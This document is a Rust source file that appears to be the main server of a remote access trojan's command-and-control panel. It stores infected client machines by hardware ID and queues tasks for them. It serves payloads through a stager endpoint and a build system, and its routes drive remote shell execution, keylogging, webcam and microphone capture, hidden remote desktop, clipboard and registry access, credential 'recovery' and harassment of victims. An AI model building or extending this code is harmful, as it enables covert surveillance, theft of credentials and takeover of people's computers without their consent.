use anyhow::Result;
use axum::{
    routing::{delete, get, post},
    Router,
};
use std::sync::Arc;
use tower_http::cors::CorsLayer;

pub mod auth;
mod c2;
mod db;
mod error;
pub mod plugins;
mod routes;
mod state;
use auth::hash_password;
use sqlx::sqlite::{SqlitePoolOptions, SqliteConnectOptions, SqliteJournalMode, SqliteSynchronous};
use std::str::FromStr;
use std::time::Duration;
use state::AppState;

#[tokio::main]
async fn main() -> Result<()> {
    rustls::crypto::ring::default_provider()
        .install_default()
        .expect("Failed to install rustls crypto provider");

    tracing_subscriber::fmt()
        .with_env_filter(
            tracing_subscriber::EnvFilter::try_from_default_env()
                .unwrap_or_else(|_| tracing_subscriber::EnvFilter::new("info")),
        )
        .init();
    tracing::info!("Starting Core Server...");

    let connection_options = SqliteConnectOptions::from_str("sqlite://cumster.db?mode=rwc")?
        .journal_mode(SqliteJournalMode::Wal)
        .synchronous(SqliteSynchronous::Normal)
        .foreign_keys(true)
        .busy_timeout(Duration::from_secs(5));

    let db = SqlitePoolOptions::new()
        .max_connections(5)
        .connect_with(connection_options)
        .await?;

    sqlx::query(
        "CREATE TABLE IF NOT EXISTS clients (
            hwid TEXT PRIMARY KEY,
            info_json TEXT NOT NULL,
            last_seen DATETIME DEFAULT CURRENT_TIMESTAMP
        );",
    )
    .execute(&db)
    .await?;

    sqlx::query(
        "CREATE TABLE IF NOT EXISTS client_notes (
            hwid TEXT PRIMARY KEY,
            note TEXT NOT NULL,
            FOREIGN KEY(hwid) REFERENCES clients(hwid) ON DELETE CASCADE
        );",
    )
    .execute(&db)
    .await?;

    sqlx::query(
        "CREATE TABLE IF NOT EXISTS pending_tasks (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            hwid TEXT NOT NULL,
            task_blob BLOB NOT NULL,
            FOREIGN KEY(hwid) REFERENCES clients(hwid)
        );",
    )
    .execute(&db)
    .await?;

    sqlx::query(
        "CREATE TABLE IF NOT EXISTS task_results (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            hwid TEXT NOT NULL,
            plugin_id INTEGER NOT NULL,
            status TEXT NOT NULL,
            message TEXT,
            data BLOB,
            created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
            FOREIGN KEY(hwid) REFERENCES clients(hwid)
        );",
    )
    .execute(&db)
    .await?;

    sqlx::query(
        "CREATE TABLE IF NOT EXISTS operators (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            username TEXT UNIQUE NOT NULL,
            password_hash TEXT NOT NULL,
            role TEXT NOT NULL DEFAULT 'operator',
            created_at DATETIME DEFAULT CURRENT_TIMESTAMP
        );",
    )
    .execute(&db)
    .await?;

    sqlx::query(
        "CREATE TABLE IF NOT EXISTS operator_sessions (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            operator_id INTEGER NOT NULL,
            token TEXT UNIQUE NOT NULL,
            created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
            FOREIGN KEY(operator_id) REFERENCES operators(id) ON DELETE CASCADE
        );",
    )
    .execute(&db)
    .await?;

    sqlx::query(
        "CREATE TABLE IF NOT EXISTS activity_log (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            hwid TEXT,
            action TEXT NOT NULL,
            plugin_id INTEGER,
            created_at DATETIME DEFAULT CURRENT_TIMESTAMP
        );",
    )
    .execute(&db)
    .await?;

    sqlx::query(
        "CREATE TABLE IF NOT EXISTS hwid_usernames (
            hwid TEXT PRIMARY KEY,
            username TEXT NOT NULL
        );",
    )
    .execute(&db)
    .await?;

    sqlx::query(
        "CREATE TABLE IF NOT EXISTS settings (
            key TEXT PRIMARY KEY,
            value TEXT NOT NULL,
            updated_at DATETIME DEFAULT CURRENT_TIMESTAMP
        );",
    )
    .execute(&db)
    .await?;

    sqlx::query(
        "CREATE TABLE IF NOT EXISTS builds (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            target TEXT NOT NULL,
            mode TEXT NOT NULL,
            config_json TEXT NOT NULL,
            artifact_path TEXT,
            artifact_size INTEGER,
            status TEXT NOT NULL DEFAULT 'success',
            created_at DATETIME DEFAULT CURRENT_TIMESTAMP
        );",
    )
    .execute(&db)
    .await?;

    sqlx::query(
        "CREATE TABLE IF NOT EXISTS window_watcher_rules (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            hwid TEXT NOT NULL,
            pattern TEXT NOT NULL,
            created_at DATETIME DEFAULT CURRENT_TIMESTAMP
        );",
    )
    .execute(&db)
    .await?;

    sqlx::query(
        "CREATE TABLE IF NOT EXISTS window_watcher_alerts (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            hwid TEXT NOT NULL,
            window_title TEXT NOT NULL,
            matched_pattern TEXT NOT NULL,
            created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
            FOREIGN KEY(hwid) REFERENCES clients(hwid) ON DELETE CASCADE
        );",
    )
    .execute(&db)
    .await?;

    // Create performance indexes
    sqlx::query("CREATE INDEX IF NOT EXISTS idx_pending_tasks ON pending_tasks(hwid);")
        .execute(&db)
        .await?;

    sqlx::query("CREATE INDEX IF NOT EXISTS idx_task_results ON task_results(hwid);")
        .execute(&db)
        .await?;

    sqlx::query("CREATE INDEX IF NOT EXISTS idx_ww_rules_hwid ON window_watcher_rules(hwid);")
        .execute(&db)
        .await?;

    sqlx::query("CREATE INDEX IF NOT EXISTS idx_ww_alerts_hwid ON window_watcher_alerts(hwid);")
        .execute(&db)
        .await?;

    sqlx::query("CREATE INDEX IF NOT EXISTS idx_activity_log ON activity_log(created_at DESC);")
        .execute(&db)
        .await?;

    // Migration: add build_log to builds table if not exists
    let _ = sqlx::query("ALTER TABLE builds ADD COLUMN build_log TEXT DEFAULT '';")
        .execute(&db)
        .await;

    // Seed default operator if no operators exist
    {
        use sqlx::Row;
        let count: i64 = sqlx::query("SELECT COUNT(*) as cnt FROM operators")
            .fetch_one(&db)
            .await?
            .get("cnt");
        if count == 0 {
            let default_hash = hash_password("changeme");
            sqlx::query("INSERT INTO operators (username, password_hash, role) VALUES (?, ?, ?)")
                .bind("admin")
                .bind(&default_hash)
                .bind("admin")
                .execute(&db)
                .await?;
            tracing::info!("Seeded default operator: admin / changeme");
        }
    }

    // Seed default settings if none exist
    {
        use sqlx::Row;
        let count: i64 = sqlx::query("SELECT COUNT(*) as cnt FROM settings")
            .fetch_one(&db)
            .await?
            .get("cnt");
        if count == 0 {
            for (k, v) in [
                ("theme", "midnight"),
                ("animations", "true"),
                ("quic_port", "4433"),
                ("two_factor", "false"),
                ("notifications", "true"),
                ("payload_key", "cumster-c2-payload-aes256-key!!_"),
                ("stager_url", "http://127.0.0.1:8081/api/payload"),
            ] {
                sqlx::query("INSERT INTO settings (key, value) VALUES (?, ?)")
                    .bind(k)
                    .bind(v)
                    .execute(&db)
                    .await?;
            }
            tracing::info!("Seeded default settings");
        }
    }

    // Migrate existing clients' usernames into the persistent hwid_usernames table
    if let Ok(clients) = sqlx::query("SELECT hwid, info_json FROM clients")
        .fetch_all(&db)
        .await
    {
        for row in clients {
            use sqlx::Row;
            let hwid: String = row.get("hwid");
            let info_json: String = row.get("info_json");
            if let Ok(info) = serde_json::from_str::<shared::models::client::ClientInfo>(&info_json) {
                let _ = sqlx::query("INSERT OR IGNORE INTO hwid_usernames (hwid, username) VALUES (?, ?)")
                    .bind(&hwid)
                    .bind(&info.username)
                    .execute(&db)
                    .await;
            }
        }
    }

    // Initialize Plugin Registry
    let plugin_registry = Arc::new(plugins::PluginRegistry::new());
    plugin_registry.register(Arc::new(template_skill_server::TemplateServerPlugin::new()));

    let initial_port: String = {
        use sqlx::Row;
        sqlx::query("SELECT value FROM settings WHERE key = 'quic_port'")
            .fetch_one(&db)
            .await.map_or_else(|_| "4433".to_string(), |row| row.get("value"))
    };
    let initial_bind_addr: std::net::SocketAddr = format!("0.0.0.0:{initial_port}")
        .parse()
        .unwrap_or_else(|_| "0.0.0.0:4433".parse().unwrap());

    let (quic_addr_tx, mut quic_addr_rx) = tokio::sync::watch::channel(initial_bind_addr);

    // Initialize MaxMind GeoIP Offline DBs
    tokio::fs::create_dir_all("data").await.unwrap_or_default();
    
    let city_db_path = "data/GeoLite2-City.mmdb";
    if !tokio::fs::try_exists(city_db_path).await.unwrap_or(false) {
        tracing::info!("Downloading offline GeoLite2-City database...");
        if let Ok(resp) = reqwest::get("https://raw.githubusercontent.com/P3TERX/GeoLite.mmdb/download/GeoLite2-City.mmdb").await {
            if let Ok(bytes) = resp.bytes().await {
                let _ = tokio::fs::write(city_db_path, bytes).await;
                tracing::info!("GeoLite2-City database downloaded!");
            }
        }
    }
    
    let asn_db_path = "data/GeoLite2-ASN.mmdb";
    if !tokio::fs::try_exists(asn_db_path).await.unwrap_or(false) {
        tracing::info!("Downloading offline GeoLite2-ASN database...");
        if let Ok(resp) = reqwest::get("https://raw.githubusercontent.com/P3TERX/GeoLite.mmdb/download/GeoLite2-ASN.mmdb").await {
            if let Ok(bytes) = resp.bytes().await {
                let _ = tokio::fs::write(asn_db_path, bytes).await;
                tracing::info!("GeoLite2-ASN database downloaded!");
            }
        }
    }

    let geoip_city = Arc::new(maxminddb::Reader::open_readfile(city_db_path).ok());
    let geoip_asn = Arc::new(maxminddb::Reader::open_readfile(asn_db_path).ok());

    let state = AppState {
        db,
        plugin_registry,
        frame_relays: Arc::new(dashmap::DashMap::new()),
        input_relays: Arc::new(dashmap::DashMap::new()),
        audio_relays: Arc::new(dashmap::DashMap::new()),
        webcam_relays: Arc::new(dashmap::DashMap::new()),
        chat_relays: Arc::new(dashmap::DashMap::new()),
        keylogger_relays: Arc::new(dashmap::DashMap::new()),
        operator_sessions: Arc::new(dashmap::DashMap::new()),
        active_clients: Arc::new(dashmap::DashMap::new()),
        geoip_city,
        geoip_asn,
        quic_addr_tx: Arc::new(quic_addr_tx),
        window_watcher_rules_cache: Arc::new(dashmap::DashMap::new()),
        window_watcher_alerts_cache: Arc::new(dashmap::DashMap::new()),
    };

    let active_clients_cache = state.active_clients.clone();
    let window_watcher_alerts_cache = state.window_watcher_alerts_cache.clone();
    tokio::spawn(async move {
        loop {
            tokio::time::sleep(std::time::Duration::from_secs(60)).await;
            let now = std::time::Instant::now();
            // Retain only recently active clients in memory (seen in last 5 minutes)
            active_clients_cache.retain(|_, last_seen| now.duration_since(*last_seen).as_secs() < 300);

            // Prune alerts older than 5 minutes to keep memory footprint minimal
            window_watcher_alerts_cache.retain(|_, last_matched| last_matched.elapsed().as_secs() < 300);
        }
    });


    let api_state = state.clone();
    tokio::spawn(async move {
        let app = Router::new()
            // Public (no auth)
            .route("/api/auth/login", post(routes::auth::login))
            .route("/api/payload", get(routes::payload::serve_payload))
            // Protected (require Bearer token)
            .route("/api/auth/me", get(routes::auth::auth_me))
            .route("/api/auth/logout", post(routes::auth::logout))
            .route("/api/clients", get(routes::clients::list_clients))
            .route("/api/clients/:hwid", delete(routes::clients::delete_client))
            .route(
                "/api/clients/:hwid/notes",
                get(routes::clients::get_client_note).post(routes::clients::update_client_note),
            )
            .route(
                "/api/clients/:hwid/group",
                post(routes::clients::update_client_group),
            )
            .route(
                "/api/clients/:hwid/execute",
                post(routes::shell::execute_command),
            )
            .route(
                "/api/clients/:hwid/execute/stream",
                post(routes::shell::execute_stream_command),
            )
            .route(
                "/api/clients/:hwid/execute/stream/input",
                post(routes::shell::stream_input_command),
            )
            .route(
                "/api/clients/:hwid/files",
                post(routes::files::file_operation),
            )
            .route(
                "/api/clients/:hwid/remote-desktop",
                post(routes::remotedesktop::remote_desktop_action),
            )
            .route(
                "/api/clients/:hwid/remote-desktop/ws",
                get(routes::remotedesktop::rd_frame_ws),
            )
            .route(
                "/api/clients/:hwid/avnc",
                post(routes::avnc::avnc_action),
            )
            .route(
                "/api/clients/:hwid/avnc/ws",
                get(routes::avnc::avnc_frame_ws),
            )
            .route(
                "/api/clients/:hwid/taskmanager",
                post(routes::taskmanager::taskmanager_action),
            )
            .route(
                "/api/clients/:hwid/registry",
                post(routes::registry::registry_action),
            )
            .route(
                "/api/clients/:hwid/clipboard",
                post(routes::clipboard::clipboard_action),
            )
            .route(
                "/api/clients/:hwid/audio",
                post(routes::audio::audio_action),
            )
            .route("/api/clients/:hwid/audio/ws", get(routes::audio::audio_ws))
            .route(
                "/api/clients/:hwid/webcam",
                post(routes::webcam::webcam_action),
            )
            .route(
                "/api/clients/:hwid/webcam/ws",
                get(routes::webcam::webcam_ws),
            )
            .route(
                "/api/clients/:hwid/chat",
                post(routes::chat::chat_action),
            )
            .route(
                "/api/clients/:hwid/chat/ws",
                get(routes::chat::chat_ws),
            )
            .route(
                "/api/clients/:hwid/keylogger",
                post(routes::keylogger::keylogger_action),
            )
            .route(
                "/api/clients/:hwid/keylogger/ws",
                get(routes::keylogger::keylogger_ws),
            )
            .route(
                "/api/clients/:hwid/openurl",
                post(routes::misc::open_url),
            )
            .route(
                "/api/clients/:hwid/env",
                post(routes::env::env_action),
            )
            .route(
                "/api/clients/:hwid/recovery",
                post(routes::recovery::trigger_recovery),
            )
            .route(
                "/api/clients/:hwid/network-bench",
                post(routes::network_bench::start_network_bench),
            )
            .route(
                "/api/clients/:hwid/window-watcher/rules",

                get(routes::window_watcher::list_rules).post(routes::window_watcher::add_rule),
            )
            .route(
                "/api/clients/:hwid/window-watcher/rules/:rule_id",
                delete(routes::window_watcher::delete_rule),
            )
            .route(
                "/api/clients/:hwid/trolling/overlay",
                post(routes::trolling::set_overlay),
            )
            .route(
                "/api/clients/:hwid/trolling/rotation",
                post(routes::trolling::set_rotation),
            )
            .route(
                "/api/clients/:hwid/trolling/taskbar",
                post(routes::trolling::set_taskbar),
            )
            .route(
                "/api/clients/:hwid/trolling/desktop",
                post(routes::trolling::set_desktop),
            )
            .route(
                "/api/clients/:hwid/trolling/input",
                post(routes::trolling::set_input_lock),
            )
            .route(
                "/api/clients/:hwid/trolling/loop",
                post(routes::trolling::set_loop),
            )
            .route(
                "/api/clients/:hwid/trolling/volume",
                post(routes::trolling::set_volume),
            )
            .route(
                "/api/clients/:hwid/trolling/mic",
                post(routes::trolling::set_mic),
            )
            .route(
                "/api/clients/:hwid/trolling/wallpaper",
                post(routes::trolling::set_wallpaper),
            )
            .route(
                "/api/clients/:hwid/trolling/tts",
                post(routes::trolling::tts_speak),
            )
            .route(
                "/api/clients/:hwid/window-watcher/alerts",
                get(routes::window_watcher::list_alerts),
            )
            .route(
                "/api/clients/:hwid/window-watcher/alerts/:alert_id",
                delete(routes::window_watcher::delete_alert),
            )

            .route(
                "/api/clients/:hwid/results",
                get(routes::results::get_results),
            )
            .route(
                "/api/dashboard/stats",
                get(routes::dashboard::dashboard_stats),
            )
            .route(
                "/api/settings",
                get(routes::settings::get_settings).put(routes::settings::update_settings),
            )
            .route(
                "/api/settings/restart-listener",
                post(routes::settings::restart_listener),
            )
            .route(
                "/api/builds",
                get(routes::builds::list_builds).post(routes::builds::create_build),
            )
            .route(
                "/api/builds/trigger",
                post(routes::builds::trigger_build),
            )
            .route(
                "/api/builds/status/:id",
                get(routes::builds::get_build_status),
            )
            .route(
                "/api/builds/download/:filename",
                get(routes::builds::download_build),
            )
            .route(
                "/assets/flags/:filename",
                get(serve_flag),
            )
            .route(
                "/assets/os/:filename",
                get(serve_os_icon),
            )
            .layer(CorsLayer::permissive())
            .with_state(api_state);

        let listener = tokio::net::TcpListener::bind("0.0.0.0:8081")
            .await
            .unwrap();
        tracing::info!("HTTP API listening on 0.0.0.0:8081 (All Interfaces)");
        axum::serve(listener, app).await.unwrap();
    });

    // Run the QUIC server listener in a cancellable loop
    loop {
        let current_addr = *quic_addr_rx.borrow();

        let endpoint = match shared::network::create_server_endpoint(current_addr) {
            Ok(ep) => {
                tracing::info!("QUIC Server listening on {}", current_addr);
                ep
            }
            Err(e) => {
                tracing::error!("Failed to create QUIC server endpoint on {}: {}", current_addr, e);
                // If it fails to bind, wait until watch channel receives a new address, or wait 5s
                tokio::select! {
                    res = quic_addr_rx.changed() => {
                        if res.is_ok() {
                            tracing::info!("Received new QUIC address update, retrying bind...");
                        }
                    }
                    () = tokio::time::sleep(std::time::Duration::from_secs(5)) => {}
                }
                continue;
            }
        };

        let mut restart_triggered = false;
        loop {
            tokio::select! {
                incoming = endpoint.accept() => {
                    if let Some(incoming) = incoming {
                        let state_clone = state.clone();
                        tokio::spawn(async move {
                            match incoming.await {
                                Ok(connection) => {
                                    tracing::debug!("Client connected from {}", connection.remote_address());
                                    if let Err(e) = c2::handle_client(connection, state_clone).await {
                                        tracing::error!("Client handling error: {}", e);
                                    }
                                }
                                Err(e) => tracing::error!("Connection failed: {}", e),
                            }
                        });
                    } else {
                        break;
                    }
                }
                res = quic_addr_rx.changed() => {
                    if res.is_ok() {
                        tracing::info!("QUIC Listener restart requested. Tearing down endpoint on {}...", current_addr);
                        restart_triggered = true;
                        break;
                    }
                }
            }
        }

        if restart_triggered {
            endpoint.close(0u32.into(), b"Restarting");
            tokio::time::sleep(std::time::Duration::from_millis(500)).await;
        }
    }
}

async fn serve_flag(
    axum::extract::Path(filename): axum::extract::Path<String>,
) -> impl axum::response::IntoResponse {
    use axum::response::IntoResponse;
    if filename.contains("..") || filename.contains('/') || filename.contains('\\') {
        return (axum::http::StatusCode::BAD_REQUEST, "Invalid filename").into_response();
    }
    let path = std::path::Path::new("server/packages/ui/assets/flags").join(&filename);
    match tokio::fs::read(&path).await {
        Ok(bytes) => {
            let content_type = if filename.ends_with(".png") {
                "image/png"
            } else if filename.ends_with(".ico") {
                "image/x-icon"
            } else {
                "application/octet-stream"
            };
            
            axum::response::Response::builder()
                .header(axum::http::header::CONTENT_TYPE, content_type)
                .body(axum::body::Body::from(bytes))
                .unwrap_or_else(|_| (axum::http::StatusCode::INTERNAL_SERVER_ERROR, "Internal Error").into_response())
        }
        Err(_) => (axum::http::StatusCode::NOT_FOUND, "Not Found").into_response()
    }
}

async fn serve_os_icon(
    axum::extract::Path(filename): axum::extract::Path<String>,
) -> impl axum::response::IntoResponse {
    use axum::response::IntoResponse;
    if filename.contains("..") || filename.contains('/') || filename.contains('\\') {
        return (axum::http::StatusCode::BAD_REQUEST, "Invalid filename").into_response();
    }
    let path = std::path::Path::new("server/packages/ui/assets/os").join(&filename);
    match tokio::fs::read(&path).await {
        Ok(bytes) => {
            let content_type = if filename.ends_with(".png") {
                "image/png"
            } else {
                "application/octet-stream"
            };
            
            axum::response::Response::builder()
                .header(axum::http::header::CONTENT_TYPE, content_type)
                .body(axum::body::Body::from(bytes))
                .unwrap_or_else(|_| (axum::http::StatusCode::INTERNAL_SERVER_ERROR, "Internal Error").into_response())
        }
        Err(_) => (axum::http::StatusCode::NOT_FOUND, "Not Found").into_response()
    }
}
